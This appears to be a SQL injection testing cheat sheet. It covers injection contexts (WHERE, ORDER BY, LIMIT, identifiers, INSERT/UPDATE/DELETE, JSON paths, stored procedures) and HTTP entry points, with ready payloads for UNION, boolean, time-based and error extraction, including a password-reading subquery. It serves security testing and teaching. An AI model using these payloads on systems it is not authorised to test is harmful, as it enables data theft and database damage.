# Injection Contexts & Entry Points

**Before any payload, identify where in the query your input lands and how it is
delimited.** The breakout differs completely between a quoted `WHERE` string, a numeric
`WHERE`, an `ORDER BY`, a `LIMIT`, an identifier, and an `INSERT`. Guessing wastes
requests and trips WAFs. Legend: `‹…›` placeholder · `⚑` gotcha · `★` high-signal.

Probe order: send the value alone, then `'`, then `''`, then `\`, then a numeric
arithmetic pair (`3-1` vs `4-2`), then a comment (`-- -`, `#`, `/**/`), recording what
errors, what changes, and what stays identical.

---

## Part 1 — Query-clause contexts

### Context A — WHERE, string (single-quoted) ★
`... WHERE name = 'HERE'`. The single most common context.
- Breakout: close the quote, add logic, comment the tail.
  ```sql
  ' OR 1=1-- -
  ' UNION SELECT NULL,NULL-- -
  ' AND SLEEP(5)-- -
  ```
- ⚑ If `'` is escaped to `\'`, try a backslash to eat the app's escaper
  (`\' OR 1=1-- -` → `...\\' OR 1=1`), or switch to a **numeric** parameter, or use
  a context that needs no quote (identifier/ORDER BY/numeric).
- ⚑ Double-quoted string context (`"HERE"`) exists in MySQL `ANSI_QUOTES` off, and in
  MSSQL/PostgreSQL `"` is an *identifier* quote — know your DBMS (`04`).

### Context B — WHERE, numeric (unquoted) ★
`... WHERE id = HERE`. No quote to escape — inject directly.
```sql
1 OR 1=1
1 UNION SELECT NULL,NULL
0 OR SLEEP(5)
```
- ⚑ Confirm it's truly numeric: `id=3-1` returns the `id=2` page (arithmetic evaluated) →
  numeric injection; `id=3-1` returns the `id=3` page or errors → it's quoted/validated.
- Numeric contexts bypass `'`-only filters and single-quote WAF rules entirely.

### Context C — ORDER BY
`... ORDER BY HERE`. **UNION/OR/AND/WHERE are not valid here** — the parser rejects them.
- Confirm injection with a boolean/error oracle built from an expression:
  ```sql
  -- column index still orders; a subquery/CASE reveals injection:
  ORDER BY (CASE WHEN (1=1) THEN name ELSE id END)        -- order flips → boolean oracle
  ORDER BY (SELECT CASE WHEN (1=1) THEN 1 ELSE 1/0 END)   -- error when FALSE (error oracle)
  ORDER BY 1,(SELECT 1 FROM ...)                          -- subquery injection
  ```
- Time/OOB work too: `ORDER BY (SELECT SLEEP(5))` (MySQL), `ORDER BY 1 ASC-- -` to probe.
- ⚑ Column *number* only tells you count; to extract, use the CASE/subquery oracle or a
  stacked/time channel. MySQL `LIMIT`-after-`ORDER BY` blocks UNION — see Context E and
  [PortSwigger: SQLi in query structure](https://portswigger.net/support/sql-injection-in-the-query-structure).

### Context D — GROUP BY / HAVING
`... GROUP BY HERE` / `HAVING HERE`. Similar to ORDER BY; `HAVING` accepts boolean
expressions, so a conditional oracle works directly.
```sql
GROUP BY (CASE WHEN (1=1) THEN 1 ELSE 1/0 END)
... HAVING 1=1-- -
```

### Context E — LIMIT / OFFSET
`... LIMIT HERE` or `LIMIT 10 OFFSET HERE`. Numeric, and after `ORDER BY` in MySQL where
UNION is blocked.
- MySQL: `PROCEDURE ANALYSE()` is allowed after LIMIT → error/extraction channel; or
  time-based, or a subquery:
  ```sql
  LIMIT 1,1 PROCEDURE ANALYSE(extractvalue(1,concat(0x7e,version())),1)
  LIMIT 1 OFFSET (SELECT IF(1=1,SLEEP(5),0))
  ```
- PostgreSQL/MSSQL LIMIT/TOP contexts: a subquery `(SELECT ...)` often parses.
  See [MySQL LIMIT-clause injection notes](https://seclists.org/pauldotcom/2013/q2/26).

### Context F — Column / table **identifier** injection ★
Input used as a column or table *name*, e.g. `ORDER BY ‹userCol›`, `SELECT ‹col› FROM t`,
or a dynamic table `FROM ‹tbl›`. Often backtick/`"`-quoted, or unquoted.
- Backtick breakout (MySQL): `` `)...`` or inject a subquery.
- ⚑ Many "safe" ORMs allow raw identifiers from user input (sort column, group field).
  These rarely accept string payloads but **do** accept a crafted identifier/subquery and
  are frequently under-tested. Also a great **boolean/time** oracle host.

### Context G — INSERT
`INSERT INTO t (a,b) VALUES ('HERE','x')`.
- Break the value, then either add columns or append a subquery:
  ```sql
  x',(SELECT @@version))-- -
  x'||(SELECT password FROM users LIMIT 1)||'        -- concat into a stored field (→ second-order read)
  x'),('injected','row')-- -                          -- extra VALUES row
  ```
- ⚑ Error/time/OOB channels shine here because `INSERT` returns no rows. Also the classic
  source of **second-order** SQLi (`08`).

### Context H — UPDATE
`UPDATE t SET a='HERE' WHERE id=1` or `SET a=1 WHERE b='HERE'`.
- In `SET`: `x',col2=(SELECT ...)-- -`. In `WHERE`: as Context A.
- ⚑ High blast radius — a mis-scoped `WHERE` breakout can modify every row. Use read-only
  subqueries/time/OOB to confirm; never demonstrate with a destructive `SET`.

### Context I — DELETE
`DELETE FROM t WHERE id=HERE`. Treat like WHERE, but **never** fire `OR 1=1` (deletes all
rows). Confirm only with a side-effect-free channel (time/OOB/error), e.g.
`id=1 AND SLEEP(5)` — not `id=1 OR 1=1`.

### Context J — Nested subquery / function argument
`... WHERE id IN (SELECT id FROM t WHERE x='HERE')`, or inside `CONCAT(...,'HERE',...)`.
Count the parentheses you must close; a stray `)` is the usual fix:
```sql
')) UNION SELECT NULL-- -
```

### Context K — JSON path functions
Input placed inside a JSON accessor the DB evaluates: MySQL `JSON_EXTRACT(doc,'$.‹HERE›')`
/ `->`/`->>`, PostgreSQL `doc->>'HERE'` / `jsonb_path_query`. Break the path string:
```sql
$.a') = 'x' OR 1=1-- -
```
⚑ Also the *bypass* surface (JSON syntax confuses WAFs) — see `05` and `08`.

### Context L — Stored procedure / dynamic SQL inside the DB
A procedure builds `EXEC('... '+@p+' ...')` (MSSQL) / `EXECUTE IMMEDIATE` (Oracle) /
`prepare`/`EXECUTE` (MySQL) from your input. You inject into server-side dynamic SQL — the
app layer may be fully parameterized yet still vulnerable *inside* the proc.
```sql
'; EXEC('SELECT ...')-- -
```

---

## Part 2 — Transport / entry points (where the parameter lives)

Test **every** input, not just visible URL/query params. Each is a potential injection
point if it reaches a query.

| Entry point | How to test / ⚑ notes |
|---|---|
| **URL query / path params** | Default surface. Also REST path segments `/api/user/‹id›` and matrix params. |
| **POST body — form-urlencoded** | Every field; include hidden fields. |
| **JSON body** ★ | Inject inside each value *and* abuse JSON for WAF bypass (`05`/`08`). ⚑ Content-type matters — re-send as JSON. |
| **XML / SOAP body** | Inject inside element text and attributes; watch for second-order into XML-backed queries. |
| **Multipart / file upload fields** | Filename, field names, and metadata often land in a logging/catalog query (→ second-order, blind). |
| **HTTP headers** ★ | `User-Agent`, `Referer`, `X-Forwarded-For`, `X-Forwarded-Host`, `Host`, custom `X-*`, `Cookie` — frequently logged/queried server-side → **blind/second-order**. Classic UA SQLi in analytics/logging. |
| **Cookies** ★ | Session, tracking, "remember me", locale cookies often hit a query unparameterized. Low-visibility, under-tested. |
| **HTTP method / verb-specific params** | Some frameworks read params differently per method; try GET↔POST. |
| **GraphQL / RPC args** | Resolver args feeding raw SQL (`08`). |
| **WebSocket / SSE frames** | Same as body params; proxy the frames. |
| **Order/dup params (HPP)** | Duplicate a param to split a payload past a WAF (`05`). |

### How to probe an entry point fast
1. Baseline the normal response (length, status, a marker string).
2. Send `'` → look for 500/error/length change. Send `''` → if it *fixes* the error, strong
   SQLi signal (odd vs even quotes).
3. Numeric: `n-0` / `n*1` arithmetic equivalence.
4. Boolean pair `AND 1=1` / `AND 1=2` (string: `' AND '1'='1` / `' AND '1'='2`).
5. If all silent, go straight to **time** (`SLEEP`/`WAITFOR`/`pg_sleep`) and **OOB** —
   they confirm fully-blind points that nothing else will.

---

## "Which char do I need to break out?" cheat

| Context | Must survive to break out |
|---|---|
| WHERE string | the quote (`'` or `"`), then a comment or balanced quote |
| WHERE numeric | nothing — space + keyword is enough |
| ORDER BY / GROUP BY | `(` for a subquery/`CASE` (no UNION/OR/AND) |
| LIMIT | `(` for subquery, or `PROCEDURE ANALYSE` (MySQL) |
| Identifier | the identifier quote (`` ` ``/`"`) or a subquery `(` |
| INSERT/UPDATE value | the quote, then `,`/`)` to reach more columns |
| JSON path | the path-string quote `'` inside the accessor |

If the character you need is filtered, jump to `05-waf-and-filter-bypass.md` (encoding,
comments, logical equivalents, JSON) and `03` §H.
